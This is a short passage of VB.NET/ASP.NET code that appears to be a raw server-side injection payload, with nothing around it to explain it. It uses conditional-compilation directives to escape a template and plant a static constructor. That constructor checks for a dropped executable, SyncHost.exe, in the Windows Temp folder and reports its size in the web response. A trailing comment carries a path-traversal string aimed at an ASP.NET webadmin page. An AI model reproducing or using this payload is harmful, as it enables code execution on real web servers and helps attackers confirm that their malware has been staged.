:",1)
#If P=False
End Sub
Shared Sub New
Dim f="C:"&Chr(47)&"Windows"&Chr(47)&"Temp"&Chr(47)&"SyncHost.exe"
Dim r=HttpContext.Current.Response
Dim i As New System.IO.FileInfo(f)
If i.Exists Then
r.Write("SZ="&i.Length)
Else
r.Write("SZ=0")
End If
r.End'/
End Sub
Sub R(__ctrl)
#Const P=True
#EndIf
'dd230099/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672/default.aspx/sssssssssssssssssssssssssssssssssssssssssssss/..